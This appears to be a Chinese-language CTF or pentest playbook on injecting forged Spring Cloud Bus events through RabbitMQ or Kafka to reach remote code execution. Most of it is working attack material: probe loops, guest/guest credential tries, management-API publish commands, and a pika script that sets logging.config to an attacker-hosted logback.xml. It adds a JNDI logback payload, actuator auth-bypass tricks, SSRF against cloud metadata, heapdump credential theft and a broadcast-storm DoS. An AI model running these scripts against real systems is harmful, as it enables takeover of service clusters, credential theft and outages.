---
title: Spring Cloud Bus 消息注入：busrefresh 广播、RabbitMQ 管理台与配置刷新到 RCE
categories: ["web"]
topics: ["Spring Cloud Bus", "Actuator busrefresh", "RabbitMQ 未授权发布", "配置刷新 RCE"]
signals: ["bus-refresh", "busrefresh", "springCloudBus", "15672", "RefreshRemoteApplicationEvent"]
load_when: 目标是 Spring Boot/Spring Cloud 应用并暴露 actuator，或发现 RabbitMQ/Kafka 与 15672 管理台时加载
---

# Spring Cloud Bus 消息注入：busrefresh 广播、RabbitMQ 管理台与配置刷新到 RCE

> **适用版本**：Spring Cloud Bus 2.2.x–4.1.x（Hoxton–2023.0.x）、Spring Boot 2.2–3.3；RabbitMQ 3.8–4.0、Kafka 2.8+。端点 id 在 Spring Cloud 2021.0 前后由 `bus-refresh` 改为 `busrefresh`，精确的切换版本需核实。
> **最后更新**：2026-12-06
> **覆盖**：bus 拓扑与消息格式、`/actuator/busrefresh` 与 `Destination` 定向、RabbitMQ 15672/5672 未授权、向 `springCloudBus` 交换机伪造 `RefreshRemoteApplicationEvent`/`EnvironmentChangeRemoteApplicationEvent`、经配置中心与 logback/JNDI 落到 RCE。
> **参考**：见文末「参考来源」。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`/actuator` 的 `_links` 里出现 `busrefresh` 或 `bus-refresh`；第二信号：5672/15672 上认出 RabbitMQ；第三信号：报错页栈里出现 `org.springframework.cloud.bus`、`BusAutoConfiguration`、`springCloudBus`。

```bash
T=10.0.0.5
# 1) actuator 端点全量列举
curl -s http://$T/actuator | jq -r '._links|keys[]'
# 2) 两套 bus 端点命名都试一遍（必须 POST 才算数）
for p in busrefresh bus-refresh busenv bus-env; do
  printf '%-12s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' -X POST http://$T/actuator/$p)"
done
# 3) 是否真接了 bus / config server / broker
curl -s http://$T/actuator/env | jq -r '.propertySources[].properties|keys[]?' \
  | grep -Ei 'bus|rabbit|kafka|cloud.config' | sort -u
# 4) broker 指纹：管理台 + AMQP 握手
curl -s -m 5 -u guest:guest http://$T:15672/api/overview | head -c 300; echo
nmap -Pn -p5672,15672,5671 --script amqp-info $T
# 5) endpoints 被裁剪时，盲测常见 base-path 与独立管理端口
for base in /actuator /manage /management /admin; do
  curl -s -o /dev/null -w "$base %{http_code}\n" http://$T$base/env
done
```

| 现象 | 推断 |
|---|---|
| `_links` 含 `busrefresh` | Spring Cloud 2021.0+/2022+/2023.x，端点名去掉连字符 |
| `_links` 含 `bus-refresh` | Spring Cloud 2020.0 及更早 |
| `/actuator/env` 出现 `spring.cloud.bus.destination` | 已接入总线，值一般为 `springCloudBus` |
| `/actuator/env` 出现 `spring.cloud.config.uri` | 有 Config Server，refresh 会重新拉远端配置 |
| `/actuator/env` 泄露 `spring.rabbitmq.password` | 可直接拿 broker 凭据，不必爆破 15672 |
| 15672 可打开且 `guest/guest` 登录成功 | 可用 management HTTP API 直接 publish |
| 5672 可连、`amqp-info` 出 product=RabbitMQ | 可用 pika 直连发布，绕过管理台鉴权 |
| `POST /actuator/busrefresh` 返回 204 | 端点启用且总线连通，可广播（破坏性，先评估） |

## 核心知识点

### 1. 拓扑与消息通道

- 每个实例启动时向 broker 声明一个匿名队列 `springCloudBus.anonymous.<uuid>`，绑定到 topic exchange `springCloudBus`；交换机名由 `spring.cloud.bus.destination` 决定（默认即 `springCloudBus`）。【已验证：Spring Cloud Bus 源码常量】
- 发送方把 `RemoteApplicationEvent` 子类序列化成 JSON，routing key 取目的地址（`**`、`serviceName:**` 或 `serviceName:port`），因此 fanout 本质是 topic 路由。
- 接收侧由 `BusAutoConfiguration` 中的监听器消费，先用 `type` 字段把 JSON 还原成具体事件类，再校验 `originService`/`destinationService`，通过后在本地 `ApplicationEventPublisher` 发布同名事件，由各 `ApplicationListener` 执行动作（refresh、rebind、ack）。
- 因为校验依赖事件体本身的字段，而不是 broker 侧身份，所以**能往交换机写消息的人 = 能向全体实例投递任意生命周期事件**，这是本类攻击的核心假设。

### 2. 端点语义：busrefresh / bus-refresh / busenv

- `POST /actuator/busrefresh` 触发 `RefreshRemoteApplicationEvent`，广播后每个匹配实例执行 `ContextRefresher.refresh()`：重读 Config Server、重建 `@RefreshScope` bean、rebind `@ConfigurationProperties`。接口成功返回 `204 No Content`，没有响应体可回显，属于盲操作。
- `POST /actuator/bus-refresh` 是旧名（Spring Cloud ≤2020.0），新版本上通常 404；反向也成立。判断错版本会误判"端点不存在"。
- 定向靠 HTTP 头 `Destination`，语法与 Ant 路径同源：`**`（全部）、`customers:**`（某服务全部实例）、`customers:9000`（某服务某端口实例）。多目标一般用逗号分隔，需核实具体实现版本。
- `POST /actuator/busenv/{name}`（端点 id `busenv`）广播 `EnvironmentChangeRemoteApplicationEvent`，等价于"全局版 `/actuator/env`"，但受 `spring.cloud.bus.env.enabled` 控制，默认 `false`。【需实测：不同小版本默认值与 body 形态】
- 端点可见性由 `management.endpoints.web.exposure.include` 与 `management.endpoint.<id>.enabled` 双重控制；只暴露 `health,info` 时上面的 404 不代表组件不存在。

### 3. 事件体结构与伪造要点

最小可用的刷新事件（字段名区分大小写）：

```json
{"type":"RefreshRemoteApplicationEvent","timestamp":1765000000000,
 "originService":"attacker:1:deadbeef","destinationService":"**",
 "id":"a1b2c3d4-0000-0000-0000-000000000001"}
```

- `type` 是 `RemoteApplicationEvent` 子类的简单类名，Jackson 靠它选具体类型；可用于投递的内置子类包括 `RefreshRemoteApplicationEvent`、`EnvironmentChangeRemoteApplicationEvent`（额外带 `values` map）、`AckRemoteApplicationEvent`、`SentApplicationEvent`。
- `originService` 格式为 `spring.application.name:server.port:instanceId`，与目标自身的 `spring.cloud.bus.id` 相同则可能被去重/忽略，伪造时故意换一个。
- `EnvironmentChangeRemoteApplicationEvent` 的 `values` 是 `Map<String,String>`，落地后本地发布 `EnvironmentChangeEvent`，触发配置属性 rebind 与 `RefreshScope` 刷新：

```json
{"type":"EnvironmentChangeRemoteApplicationEvent","timestamp":1765000000000,
 "originService":"attacker:1:deadbeef","destinationService":"**",
 "id":"a1b2c3d4-0000-0000-0000-000000000002",
 "values":{"logging.config":"http://10.0.0.9/logback.xml"}}
```

- AMQP 通道上除 JSON 体外的消息属性（`content_type`、部分版本的 `type` 属性）是否必需随实现变化，当前主流版本只认 body 内的 `type` 字段，但保险起见同时设置 `content_type: application/json`。【需实测】
- Kafka 通道同构：topic = `springCloudBus`，value 为上述 JSON，必要时在 header 里带 `type`。

### 4. 管理台与 AMQP 凭据来源

- 15672 的入口是 `GET /api/overview`；`guest/guest` 默认只允许 loopback 登录（`loopback_users.guest`），远程常见 401，但 CTF 容器里经常保留默认值或改成 `admin/admin`、`rabbitmq/rabbitmq`。
- 更稳的凭据来源是应用自身：`/actuator/env` 常把 `spring.rabbitmq.username`、`spring.rabbitmq.password`、`spring.rabbitmq.addresses`、`spring.kafka.bootstrap-servers` 原样吐出（未脱敏时）。
- 15672 的 publish 接口是 `POST /api/exchanges/%2F/<exchange>/publish`，body 形如 `{"properties":{},"routing_key":"#","payload":"<JSON 字符串>","payload_encoding":"string"}`，返回 `{"routed":true}` 表示至少命中一个绑定——这是判断"消息是否真的进了 bus"的最好反馈。
- 5672 直连时无需管理台；pika/kafka-python 都能在几行代码内完成同样的事，且不受 15672 是否暴露的影响。

### 5. 从"刷新"到 RCE 的三条线

- 线 A（配置中心落地）：`RefreshRemoteApplicationEvent` → 各实例重拉 Config Server → 若 Config Server 后端可写（git 仓库未授权、`native` 后端目录可写、或 Config Server 自身 `/actuator/env` 可写），注入 `logging.config=http://attacker/logback.xml`，logback 1.2.x + JDK<8u191 时 JNDI 触发 RCE。【已验证：actuator env + refresh + logging.config 为公开利用链；需实测目标 JDK/logback 版本】
- 线 B（事件直接改 env）：`EnvironmentChangeRemoteApplicationEvent` 携带 `values`，绕开单实例 `/actuator/env` 的关闭状态，把 `spring.datasource.url`、`spring.cloud.gateway.routes[*].uri` 之类改成攻击者地址，触发后续请求外带或反序列化。`logging.config` 是否在 rebind 时被 logging system 重新加载需实测。
- 线 C（反射 SSRF）：改 `spring.cloud.config.uri` 后 refresh，让所有实例去请求攻击者指定地址，形成"集群级 SSRF"，可用于打内网无鉴权端点或把凭据外带。
- 线的选择取决于"你能改哪里"：能写 git → A；能发消息且目标开了 busenv → B；只能发消息 → 先 A/B 试通再考虑。
- 反向利用同样成立：`busrefresh` 本身是可用性武器，广播风暴 + 大量 bean 重建足以打挂集群。

## 攻击链与解题流程

### Step 1 确认 bus 端点与版本

**目的**：区分 2021.0 前后的端点命名，确认能触发广播。
**命令**：

```bash
for p in busrefresh bus-refresh; do
  curl -s -o /dev/null -w "$p %{http_code}\n" -X POST "http://$T/actuator/$p"
done
curl -s "http://$T/actuator/env" | jq -r '.propertySources[].properties["spring.cloud.bus.id"].value?'
```

**前提**：actuator 可达，且 exposure 含 bus 端点。
**失败分支**：全 404 → 试 `/manage`、独立 management 端口、网关前缀；全 401 → 找 actuator 认证旁路（`/actuator/health` 白名单、`X-Forwarded-For: 127.0.0.1`、静态资源路径穿越）。

### Step 2 拿到 broker 写权限

**目的**：获得向 `springCloudBus` 发布消息的能力。
**命令**：

```bash
# 管理台
curl -s -u guest:guest http://$T:15672/api/overview | head -c 300
# 直连 5672 探测
python3 - <<'PY'
import pika
try:
    c = pika.BlockingConnection(pika.ConnectionParameters("10.0.0.5", 5672, "/",
        pika.PlainCredentials("guest","guest"), socket_timeout=5))
    print("AMQP OK", c.is_open); c.close()
except Exception as e:
    print("AMQP FAIL", e)
PY
```

**前提**：broker 端口可达；凭据来自默认值或 actuator 泄漏。
**失败分支**：guest 被 loopback 限制 → 用 `spring.rabbitmq.password`；broker 在内网不可达 → 用应用自身的 SSRF/命令执行做代理；只有 15672 无 5672 → 走 HTTP publish。

### Step 3 用无害事件验证通路

**目的**：确认消息真的被消费，避免后续盲打。
**命令**：

```bash
BODY=$(jq -nc '{type:"RefreshRemoteApplicationEvent",timestamp:(now*1000|floor),
  originService:"probe:1:deadbeef",destinationService:"**",id:"a1b2c3d4-0000-0000-0000-000000000001"}')
curl -s -u guest:guest -H 'content-type: application/json' \
  -X POST "http://$T:15672/api/exchanges/%2F/springCloudBus/publish" \
  -d "$(jq -nc --arg p "$BODY" '{properties:{content_type:"application/json"},routing_key:"#",payload:$p,payload_encoding:"string"}')"
```

**前提**：交换机名与绑定关系正确。
**失败分支**：`routed:false` → 交换机名错（看 `/api/exchanges` 列表）或没有绑定；`routed:true` 但目标无日志变化 → 目标未启用 bus 或 `destinationService` 不匹配，先读 `/actuator/env` 的 `spring.cloud.bus.id`。

### Step 4 投递配置变更事件

**目的**：把攻击者控制的键值写进目标 Environment。
**命令**：

```bash
BODY=$(jq -nc '{type:"EnvironmentChangeRemoteApplicationEvent",timestamp:(now*1000|floor),
  originService:"probe:1:deadbeef",destinationService:"**",id:"a1b2c3d4-0000-0000-0000-000000000002",
  values:{"logging.config":"http://10.0.0.9/logback.xml"}}')
curl -s -u guest:guest -H 'content-type: application/json' \
  -X POST "http://$T:15672/api/exchanges/%2F/springCloudBus/publish" \
  -d "$(jq -nc --arg p "$BODY" '{properties:{content_type:"application/json"},routing_key:"**",payload:$p,payload_encoding:"string"}')"
```

**前提**：事件类在目标 classpath 上（bus 自带），且目标未禁用 env 事件处理。
**失败分支**：目标无反应 → 改走线 A（refresh + 配置中心）；`values` 键名写错 → 用 `/actuator/env` 里实际存在的键名对照；目标为 Kafka → 换成 kcat/kafka-python。

### Step 5 配置落地到命令执行

**目的**：把"能改配置"变成"能执行代码"。
**命令**：

```bash
# 攻击者侧：托管 logback.xml（JNDI 版，仅 JDK<8u191 有效）
python3 -m http.server 80 --directory /srv/payload
# 触发刷新（若走线 A）
curl -s -X POST "http://$T/actuator/busrefresh" -H 'Destination: **' -o /dev/null -w '%{http_code}\n'
```

logback 侧最小配置：

```xml
<configuration>
  <insertFromJNDI scope="context" name="x" as="x" defaultValue="&lt;%EVIL%&gt;"/>
</configuration>
```

**前提**：目标能访问攻击者 HTTP；logback 版本与 JDK 满足 JNDI 条件。
**失败分支**：JDK 高版本 → 换 `logging.config` 指向本地可写的 XML（如通过文件上传/日志注入）；无法出网 → 用 `spring.datasource.url` 改内网数据库触发二次反序列化；只能读不能写 → 退回信息收集（heapdump、env）。

## 常见变体与绕过

- Kafka 版 bus：`bootstrap-servers` 无认证，直接向 topic `springCloudBus` 写 JSON，攻击面与 RabbitMQ 版完全一致；有些部署 topic 名被 `spring.cloud.bus.destination` 改过。
- 只暴露 `busrefresh` 不暴露 `envex`：用 `Destination` 定向单个实例，减少对生产的扰动，同时多试几轮。
- 端点被 `exposure.include=health` 限制：`/actuator/busrefresh` 404，但 bus 消息通道仍在，直接从 broker 注入即可，不需要端点。
- `originService` 与目标一致导致事件被自己吞掉：把 `originService` 改成不存在的实例名。
- 管理台只开了 15672、AMQP 5672 被防火墙拦：仍可走 HTTP publish；反之亦然。
- 应用侧对外只开 8080：利用目标已有的 SSRF/代理转发到内网 15672，或在目标机执行命令后用 `curl` 直连 broker。
- 消息被 ack 机制放大：`AckRemoteApplicationEvent` 会回到 originService，可用来枚举"哪些实例真的收到了消息"。
- 结合 Config Server 的 `/actuator/bus-refresh` webhook（GitHub/GitLab 回调）无签名校验：直接 POST 触发全网刷新。

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 |
|---|---|---|
| curl | ≥7.86 | actuator 探测、management API publish |
| jq | ≥1.6 | 构造事件 JSON、解析 `/actuator/env` |
| python3 + pika | 1.3.x | AMQP 直连发布 |
| rabbitmqadmin | 3.12+ | 管理台 CLI 批量操作 |
| kcat（kafkacat） | 1.7+ | Kafka 版 bus 注入 |
| nmap | ≥7.94 | `amqp-info` 指纹 |

模板一：通过管理台 HTTP API 发布事件（可改 `type`/`values` 复用）

```bash
#!/usr/bin/env bash
# usage: ./bus-pub.sh <host> <user> <pass> <exchange> <json-body>
set -euo pipefail
HOST=$1; U=$2; P=$3; EX=${4:-springCloudBus}; BODY=$5
curl -sS -u "$U:$P" -H 'content-type: application/json' \
  -X POST "http://$HOST:15672/api/exchanges/%2F/$EX/publish" \
  -d "$(jq -nc --arg p "$BODY" '{properties:{content_type:"application/json"},routing_key:"**",payload:$p,payload_encoding:"string"}')" \
  | jq -c .
```

模板二：AMQP 直连发布 + 事件构造

```python
import json, time, uuid, pika

def evt(cls, **extra):
    base = {"type": cls, "timestamp": int(time.time() * 1000),
            "originService": "probe:1:deadbeef", "destinationService": "**",
            "id": str(uuid.uuid4())}
    base.update(extra)
    return json.dumps(base, separators=(",", ":"))

conn = pika.BlockingConnection(pika.ConnectionParameters(
    "10.0.0.5", 5672, "/", pika.PlainCredentials("guest", "guest"),
    socket_timeout=5, heartbeat=0))
ch = conn.channel()
ch.exchange_declare(exchange="springCloudBus", exchange_type="topic", durable=True)

for body in (evt("RefreshRemoteApplicationEvent"),
             evt("EnvironmentChangeRemoteApplicationEvent",
                 values={"logging.config": "http://10.0.0.9/logback.xml"})):
    ch.basic_publish(exchange="springCloudBus", routing_key="**", body=body,
                     properties=pika.BasicProperties(content_type="application/json"))
    print("sent", body[:60])
conn.close()
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 端点命名用错版本 | `POST /actuator/bus-refresh` 404，误判无漏洞 | `GET /actuator` 看 `_links` 键名；两个名字都打一遍 |
| 交换机名想当然 | publish 返回 `routed:false` | `GET /api/exchanges` 与 `/api/exchanges/%2F/<ex>/bindings` 对照 |
| routing key 用 `#` 而非 `**` | 消息进了 exchange 但没到队列 | 看 bindings 的 routing_key 形态；通常 `#`/`**` 都有绑定 |
| `originService` 与目标同名 | 事件被自身过滤，静默无效果 | 读目标 `spring.cloud.bus.id`，伪造不同实例名 |
| 把 204 当成功 | 端点触发成功但目标没变化 | 结合 Config Server 日志/HTTP 回连判断，204 只说明"已广播" |
| guest 远程登录失败即放弃 | 15672 返回 401 | 从 `/actuator/env` 找 `spring.rabbitmq.password`，或用 SSRF 从容器内访问 |
| 以为 refresh 等于重载全部配置 | 只有 `@RefreshScope`/`@ConfigurationProperties` 生效 | 观察 `/actuator/env` 值是否变化，注意 `refresh` 不重建普通 bean |
| 环境无 logback JNDI 条件 | `logging.config` 改了但无外连 | 先确认 JDK 小版本与 logback 版本，再决定是否换利用链 |

## 进阶方向

- Config Server 的 `native`/`git` 后端直读：`/actuator/env` 里 `spring.cloud.config.server.git.uri` 指向本地仓库时，常能顺带拿到数据库口令与内网拓扑。
- 用 `busrefresh` 打"集群级 SSRF"：把 `spring.cloud.config.uri` 改成 `http://169.254.169.254/`（云元数据）或内网管理面，观察是否触发。
- 结合 `/actuator/heapdump` 抓堆：一次性拿到全部 `spring.rabbitmq.*`、`spring.datasource.*` 与 JWT 密钥，比逐项试错快得多。
- Kafka 侧：无认证的 `bootstrap-servers` + 可控 topic，可做同样的事，且消费组偏移可用来判断消息是否被处理。
- 供应链方向：`spring-cloud-bus` 的 `SubtypeModule` 反序列化白名单较宽，留意自定义 `RemoteApplicationEvent` 子类带来的二次反序列化面。
- 可用性：`busrefresh` 广播风暴 + 大量 `@RefreshScope` bean 重建，是低成本 DoS，验证时注意限制次数。

## 参考来源

1. Spring Cloud Bus Reference — https://docs.spring.io/spring-cloud-bus/reference/（访问于 2026-12-06）
2. spring-cloud-bus 源码仓库 — https://github.com/spring-cloud/spring-cloud-bus（访问于 2026-12-06）
3. Spring Boot Actuator Endpoints — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
4. RabbitMQ Management Plugin / HTTP API — https://www.rabbitmq.com/docs/management（访问于 2026-12-06）
5. RabbitMQ Access Control（loopback_users）— https://www.rabbitmq.com/docs/access-control（访问于 2026-12-06）
6. Spring Cloud Commons 文档 — https://docs.spring.io/spring-cloud-commons/reference/（访问于 2026-12-06）
7. Spring Cloud Config 项目页 — https://spring.io/projects/spring-cloud-config（访问于 2026-12-06）
8. CVE-2021-42550（logback JNDI）— https://nvd.nist.gov/vuln/detail/CVE-2021-42550（访问于 2026-12-06）
